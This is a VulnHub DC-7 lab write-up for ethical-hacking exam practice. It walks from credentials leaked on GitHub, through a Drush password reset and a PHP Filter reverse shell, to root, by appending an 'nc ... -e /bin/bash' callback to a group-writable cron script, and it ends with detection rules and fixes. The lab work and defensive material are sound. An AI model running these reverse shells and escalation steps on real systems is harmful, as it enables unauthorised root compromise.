---
title: "DC-7: Drupal Drush Shell to Root via a www-data-Writable Cron Script"
type: lab
section: "Extra practice: EH practical exam prep"
source: VulnHub
attack: [T1595.001, T1593.003, T1552.001, T1078, T1098, T1505.003, T1059.004, T1053.003]
tools: [netdiscover, Nmap, GitHub, SSH, Drush, netcat, msfvenom]
tags: [vulnhub, boot2root, drupal, osint, credential-reuse, cron, privilege-escalation]
---

# DC-7: Drupal Drush Shell to Root via a www-data-Writable Cron Script

## Objective

Fully compromise DC-7 (VulnHub) from my own Kali machine on a VirtualBox host-only network. The box says that brute forcing probably won't work and that you have to think "outside" the box.

## Environment

- Attacker: Kali Linux, 192.168.56.102 (VirtualBox host-only network)
- Target: DC-7 (VulnHub), 192.168.56.119, mapped to `dc7` in `/etc/hosts`

## What I did

1. Found the target with a netdiscover ARP scan, added `192.168.56.119 dc7` to `/etc/hosts` and ran a service scan (`-A` covers Nmap's 1,000 most common ports):
   ```
   nmap -A dc7
   ```
   Two ports: 22 (OpenSSH 7.4p1) and 80 (Apache 2.4.25, Drupal 8).

2. The home page repeated the "outside the box" hint, and its footer credited `@DC7USER`. I took that as a pointer to look outside the web application.

3. The GitHub account `Dc7User` has a public repository, `staffdb`, with the PHP code for a staff database. Its `config.php` contains a database username (`dc7user`) and password in plain text.

4. The same username and password worked for SSH on the box, so no exploit was needed for the first login.

5. Basic enumeration as `dc7user`: the `mbox` file held mail from root's cron job, `/opt/scripts/backups.sh`. The two messages in my screenshot are 15 minutes apart. The script uses Drush (Drupal's command-line tool) to dump the site's database, archives the site and encrypts both files with GPG.

6. Drush's `user-password` command can reset any Drupal user's password without knowing the old one, as long as the account running it can read the site's settings. `dc7user` could:
   ```
   cd /var/www/html
   drush user-password admin --password=<new password>
   ```

7. Logged in to Drupal as `admin` with the new password. Drupal 8 no longer includes the **PHP Filter** module, so I downloaded release 8.x-1.0 from drupal.org, uploaded it through **Extend > Install new module** and enabled it. It lets a page run PHP code stored in its content.

8. Created a **Basic page** with the PHP text format and the pentestmonkey `php-reverse-shell.php` as its body, set to call back to my Kali machine on port 4444.

9. Caught the shell as `www-data`. For a second shell I generated a one-line netcat payload with msfvenom (`cmd/unix/reverse_netcat`) and ran it from the first one, connecting back on port 8888.

10. `ls -la /opt/scripts/backups.sh` showed `-rwxrwxr-x 1 root www-data`: root owns the script, but the `www-data` group can write to it. Appended a reverse shell:
    ```
    echo "nc 192.168.56.102 7777 -e /bin/bash" >> /opt/scripts/backups.sh
    ```

11. Started a listener and waited for the next cron run. Root's cron job ran the script and connected back:
    ```
    nc -nvlp 7777
    id
    uid=0(root) gid=0(root) groups=0(root)
    ```

12. Read `/root/theflag.txt`, the box's own congratulations message.

## What I found

- A public repository leaked an application password, and the same password worked for SSH. That turned open-source research into direct access.
- Any account that can run Drush against the site has full control of Drupal, so SSH access as `dc7user` was as good as a Drupal administrator login.
- A Drupal administrator can install PHP Filter and run code. This is authenticated RCE by design.
- `backups.sh` was writable by the web server's group while root's cron job ran it. One wrong file permission led straight from a web shell to root.

## How I found it

**Recon and the OSINT foothold**

![ARP scan of the host-only network](images/dc7/01.png)
![/etc/hosts entry for dc7](images/dc7/02.png)
![nmap -A against dc7 — SSH and Apache/Drupal 8](images/dc7/03.png)
![DC-7 homepage — "think outside the box" hint, @DC7USER credited](images/dc7/04.png)
![@DC7USER's public GitHub repo, staffdb](images/dc7/05.png)
![config.php committed to the repo with a plaintext DB credential](images/dc7/06.png)
![SSH login as dc7user, reusing the leaked credential](images/dc7/07.png)
![dc7user's home directory listing](images/dc7/08.png)
![dc7user's mbox — cron job running /opt/scripts/backups.sh as root](images/dc7/09.png)

**Drush password reset to Drupal admin RCE**

![cat of /opt/scripts/backups.sh — the drush dump/GPG-encrypt routine](images/dc7/10.png)
![Drush documentation confirming user-password can reset any account](images/dc7/11.png)
![resetting the Drupal admin password via drush from the SSH session](images/dc7/12.png)
![logged into Drupal as admin (/user/1)](images/dc7/13.png)
![Extend page — PHP Filter module present but disabled](images/dc7/14.png)
![downloading the php module release used to confirm filter behaviour](images/dc7/15.png)
![installing/enabling the module via the Install new module page](images/dc7/16.png)
![module installation confirmed successful](images/dc7/17.png)
![Extend page listing core modules, including the now-enabled filter](images/dc7/18.png)

**Shell, privilege escalation, root**

![Add content page, creating a Basic page node](images/dc7/19.png)
![the php-reverse-shell.php payload prepared, IP/port set to the Kali box](images/dc7/20.png)
![Kali terminal: sudo -i and netcat listener readied](images/dc7/21.png)
![shell caught as www-data after saving/viewing the malicious node](images/dc7/22.png)
![pivoting to a more stable mkfifo-based netcat bind shell](images/dc7/23.png)
![msfvenom generating a cmd/unix/reverse_netcat payload as a second option](images/dc7/24.png)
![catching the second shell, confirming /opt/scripts/backups.sh is root-owned but world-writable, and reading /etc/crontab](images/dc7/25.png)
![listener for the cron-triggered callback, appended command firing as root](images/dc7/26.png)
![root shell confirmed, flag file read](images/dc7/27.png)

## MITRE ATT&CK mapping

| Tactic | Technique | How it applies here |
|---|---|---|
| Reconnaissance | [T1595.001 Active Scanning: Scanning IP Blocks](https://attack.mitre.org/techniques/T1595/001/) | netdiscover host sweep and Nmap service scan |
| Reconnaissance | [T1593.003 Search Open Websites/Domains: Code Repositories](https://attack.mitre.org/techniques/T1593/003/) | Credentials found in a public GitHub repository |
| Credential Access | [T1552.001 Unsecured Credentials: Credentials In Files](https://attack.mitre.org/techniques/T1552/001/) | Plain-text password in `config.php` |
| Initial Access | [T1078 Valid Accounts](https://attack.mitre.org/techniques/T1078/) | SSH login with the leaked credentials |
| Privilege Escalation | [T1098 Account Manipulation](https://attack.mitre.org/techniques/T1098/) | Drupal `admin` password reset with Drush |
| Persistence | [T1505.003 Server Software Component: Web Shell](https://attack.mitre.org/techniques/T1505/003/) | PHP reverse shell stored in a Drupal page |
| Execution | [T1059.004 Command and Scripting Interpreter: Unix Shell](https://attack.mitre.org/techniques/T1059/004/) | Shells as `www-data` and root |
| Privilege Escalation | [T1053.003 Scheduled Task/Job: Cron](https://attack.mitre.org/techniques/T1053/003/) | Root cron job running a script that `www-data` could change |

## Detection

- **Leaked credentials:** the target can't log this. Secret scanning on the code repository, or a pre-commit hook, catches it before it is published.
- **First SSH login:** a successful `dc7user` login from an address that has never used that account.
- **Drush password reset:** `drush user-password` run by an account that doesn't normally administer the site, especially soon after an unusual login. Process logging with command lines records it.
- **PHP Filter:** a new module installed or enabled outside a planned change. Drupal's own log records module changes.
- **Reverse shell:** the web server process starting a shell or `nc`.
- **Writable cron script:** check that every script run by root's cron jobs is writable only by root. At runtime, watch for changes to those scripts by the web server account.

Example Sigma rule for the script change. The syntax has been checked with `sigma check`, but I haven't tested it against real logs.

```yaml
title: Cron Script Modified by a Web Server Account
id: c031d21e-ec65-423e-ae17-e3321b6bde4f
status: experimental
description: Detects a web server account writing to a cron location or to the folder of scripts that root's cron job runs.
tags:
    - attack.privilege-escalation
    - attack.t1053.003
logsource:
    category: file_event
    product: linux
detection:
    selection:
        TargetFilename|startswith:
            - '/opt/scripts/'
            - '/etc/cron'
            - '/var/spool/cron/'
        User:
            - 'www-data'
            - 'apache'
            - 'nginx'
    condition: selection
falsepositives:
    - Deployment jobs that run as the web server account (should be rare; allow-list them)
level: high
```

The rule depends on the user, not on the program that wrote the file. `/opt/scripts/` is specific to this box, so replace it with wherever your own cron scripts live. My change appended to an existing file, and some sensors only log new files, so this needs telemetry that records changes, such as an auditd watch or file-integrity monitoring.

## Fix/remediation

- Remove credentials from the repository and change them. Deleting the file isn't enough, because the old version stays in the Git history.
- Use a different password for each system, and SSH keys instead of passwords.
- Limit who can run Drush and who can read `settings.php`.
- Block module uploads through the web interface in production, and don't install PHP Filter.
- Make `backups.sh` owned by root and writable only by root (`chown root:root`, `chmod 755`), and check every other script that root's cron jobs run.

## Tools used

netdiscover, Nmap, a browser (GitHub and drupal.org), SSH, Drush, the pentestmonkey `php-reverse-shell.php`, netcat and msfvenom.

---

[← DC-6](lab-dc6.md) · [All EH practical exam prep labs](README.md) · [DC-8 →](lab-dc8.md)
